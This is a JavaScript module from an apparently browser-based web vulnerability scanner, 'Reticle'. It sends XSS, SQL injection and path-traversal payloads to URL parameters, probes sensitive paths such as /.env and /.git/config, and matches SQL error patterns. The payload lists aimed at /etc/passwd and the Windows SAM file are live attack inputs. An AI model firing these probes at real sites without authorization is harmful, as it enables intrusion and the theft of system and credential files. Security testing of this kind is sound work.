/**
 * Reticle - Active Testing Module
 * Sends additional probes/requests to test for vulnerabilities.
 * ONLY operates within scope and requires explicit operator activation.
 */

const ActiveTesting = (() => {
  let _enabled = false;
  let _running = false;
  let _queue = [];
  let _abortController = null;

  const XSS_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '"><img src=x onerror=alert(1)>',
    "';alert(String.fromCharCode(88,83,83))//",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    '"><svg onload=alert(1)//',
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
  ];

  const SQLI_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "1' AND '1'='1",
    "1 AND 1=1",
    "1' UNION SELECT NULL--",
    "' WAITFOR DELAY '0:0:5'--",
    "1; SELECT SLEEP(5);--",
  ];

  const PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "..\\..\\..\\windows\\system32\\config\\sam",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
  ];

  const COMMON_DIRS = [
    "/.git/config",
    "/.env",
    "/robots.txt",
    "/sitemap.xml",
    "/.htaccess",
    "/wp-admin/",
    "/admin/",
    "/administrator/",
    "/backup/",
    "/.svn/entries",
    "/server-status",
    "/server-info",
    "/phpinfo.php",
    "/info.php",
    "/test.php",
    "/debug/",
    "/api/",
    "/api/v1/",
    "/swagger.json",
    "/openapi.json",
    "/.well-known/security.txt",
    "/crossdomain.xml",
    "/clientaccesspolicy.xml",
  ];

  const SQLI_ERROR_PATTERNS = [
    /sql syntax/i,
    /mysql_fetch/i,
    /ORA-\d{5}/i,
    /PostgreSQL.*ERROR/i,
    /Microsoft.*ODBC/i,
    /unterminated.*string/i,
    /sqlite3?\.OperationalError/i,
    /com\.mysql\.jdbc/i,
    /org\.postgresql/i,
    /SQLSTATE\[/i,
  ];

  function setEnabled(enabled) {
    _enabled = enabled;
  }

  function isEnabled() {
    return _enabled;
  }

  function isRunning() {
    return _running;
  }

  function abort() {
    _running = false;
    _queue = [];
    if (_abortController) {
      _abortController.abort();
    }
  }

  /**
   * Test a specific URL parameter for XSS.
   * Returns findings array.
   */
  async function testXSS(baseUrl, paramName, originalValue) {
    if (!_enabled || !_running) return [];
    const findings = [];

    for (const payload of XSS_PAYLOADS) {
      if (!_running) break;

      try {
        const url = new URL(baseUrl);
        url.searchParams.set(paramName, payload);

        _abortController = new AbortController();
        const response = await fetch(url.toString(), {
          signal: _abortController.signal,
          credentials: "include",
        });
        const body = await response.text();

        // Check if payload is reflected unencoded
        if (body.includes(payload)) {
          findings.push({
            severity: "high",
            category: "Cross-Site Scripting (XSS)",
            title: `Reflected XSS in parameter: ${paramName}`,
            description: `The payload was reflected unencoded in the response, indicating potential XSS vulnerability.`,
            url: url.toString(),
            evidence: `Payload: ${payload}\nReflected in response body (unencoded)`,
            module: "active-xss",
          });
          break; // One confirmed is enough
        }
      } catch (e) {
        if (e.name === "AbortError") break;
      }
    }

    return findings;
  }

  /**
   * Test a specific URL parameter for SQL Injection.
   */
  async function testSQLi(baseUrl, paramName, originalValue) {
    if (!_enabled || !_running) return [];
    const findings = [];

    for (const payload of SQLI_PAYLOADS) {
      if (!_running) break;

      try {
        const url = new URL(baseUrl);
        url.searchParams.set(paramName, payload);

        _abortController = new AbortController();
        const response = await fetch(url.toString(), {
          signal: _abortController.signal,
          credentials: "include",
        });
        const body = await response.text();

        for (const pattern of SQLI_ERROR_PATTERNS) {
          if (pattern.test(body)) {
            findings.push({
              severity: "critical",
              category: "SQL Injection",
              title: `SQL error triggered in parameter: ${paramName}`,
              description: `A SQL error message was detected in the response after injecting a test payload, indicating potential SQL injection.`,
              url: url.toString(),
              evidence: `Payload: ${payload}\nError pattern matched: ${pattern.toString()}`,
              module: "active-sqli",
            });
            break;
          }
        }

        if (findings.length > 0) break;
      } catch (e) {
        if (e.name === "AbortError") break;
      }
    }

    return findings;
  }

  /**
   * Enumerate common directories/files on the target.
   */
  async function enumerateDirectories(baseOrigin) {
    if (!_enabled || !_running) return [];
    const findings = [];

    for (const path of COMMON_DIRS) {
      if (!_running) break;

      try {
        const url = baseOrigin + path;
        _abortController = new AbortController();
        const response = await fetch(url, {
          method: "HEAD",
          signal: _abortController.signal,
          credentials: "include",
        });

        if (response.status === 200 || response.status === 403) {
          findings.push({
            severity: "info",
            category: "Directory/File Discovery",
            title: `Discovered: ${path} (${response.status})`,
            description: `The path ${path} returned status ${response.status}, indicating it exists on the server.`,
            url: url,
            evidence: `HTTP ${response.status} ${response.statusText}`,
            module: "active-enum",
          });
        }
      } catch (e) {
        if (e.name === "AbortError") break;
      }
    }

    return findings;
  }

  /**
   * Test path traversal on a parameter.
   */
  async function testPathTraversal(baseUrl, paramName) {
    if (!_enabled || !_running) return [];
    const findings = [];

    for (const payload of PATH_TRAVERSAL_PAYLOADS) {
      if (!_running) break;

      try {
        const url = new URL(baseUrl);
        url.searchParams.set(paramName, payload);

        _abortController = new AbortController();
        const response = await fetch(url.toString(), {
          signal: _abortController.signal,
          credentials: "include",
        });
        const body = await response.text();

        // Check for unix/windows file indicators
        if (body.includes("root:") || body.includes("[boot loader]") || body.includes("daemon:")) {
          findings.push({
            severity: "critical",
            category: "Path Traversal",
            title: `Path traversal in parameter: ${paramName}`,
            description: `System file content detected in response after path traversal payload.`,
            url: url.toString(),
            evidence: `Payload: ${payload}\nResponse contains system file indicators`,
            module: "active-traversal",
          });
          break;
        }
      } catch (e) {
        if (e.name === "AbortError") break;
      }
    }

    return findings;
  }

  /**
   * Run a full scan on a URL with parameters.
   * Operator must explicitly start this.
   */
  async function runScan(targetUrl, options = {}) {
    if (!_enabled) return { error: "Active testing is disabled" };
    _running = true;

    const results = {
      target: targetUrl,
      startTime: Date.now(),
      findings: [],
    };

    try {
      const url = new URL(targetUrl);

      // Directory enumeration
      if (options.enumerate !== false) {
        const enumFindings = await enumerateDirectories(url.origin);
        results.findings.push(...enumFindings);
      }

      // Parameter testing
      if (url.searchParams.toString() && options.testParams !== false) {
        for (const [param, value] of url.searchParams.entries()) {
          if (!_running) break;

          if (options.xss !== false) {
            const xssFindings = await testXSS(targetUrl, param, value);
            results.findings.push(...xssFindings);
          }

          if (options.sqli !== false) {
            const sqliFindings = await testSQLi(targetUrl, param, value);
            results.findings.push(...sqliFindings);
          }

          if (options.traversal !== false) {
            const travFindings = await testPathTraversal(targetUrl, param);
            results.findings.push(...travFindings);
          }

          // New injection modules
          if (options.ssti !== false && _running) {
            try {
              const sstiResult = await SSTIInjection.testParameter(targetUrl, param);
              if (sstiResult.findings) results.findings.push(...sstiResult.findings);
            } catch (e) {}
          }

          if (options.cmdi !== false && _running) {
            try {
              const cmdResult = await CmdInjection.testParameter(targetUrl, param);
              if (cmdResult.findings) results.findings.push(...cmdResult.findings);
            } catch (e) {}
          }

          if (options.crlf !== false && _running) {
            try {
              const crlfResult = await CRLFInjection.testParameter(targetUrl, param);
              if (crlfResult.findings) results.findings.push(...crlfResult.findings);
            } catch (e) {}
          }

          if (options.ldap !== false && _running) {
            try {
              const ldapResult = await LDAPInjection.testParameter(targetUrl, param);
              if (ldapResult.findings) results.findings.push(...ldapResult.findings);
            } catch (e) {}
          }

          if (options.nosql !== false && _running) {
            try {
              const nosqlResult = await NoSQLInjection.testParameter(targetUrl, param);
              if (nosqlResult.findings) results.findings.push(...nosqlResult.findings);
            } catch (e) {}
          }
        }
      }
    } catch (e) {
      results.error = e.message;
    }

    _running = false;
    results.endTime = Date.now();
    results.duration = results.endTime - results.startTime;
    return results;
  }

  return {
    setEnabled,
    isEnabled,
    isRunning,
    abort,
    testXSS,
    testSQLi,
    testPathTraversal,
    enumerateDirectories,
    runScan,
  };
})();
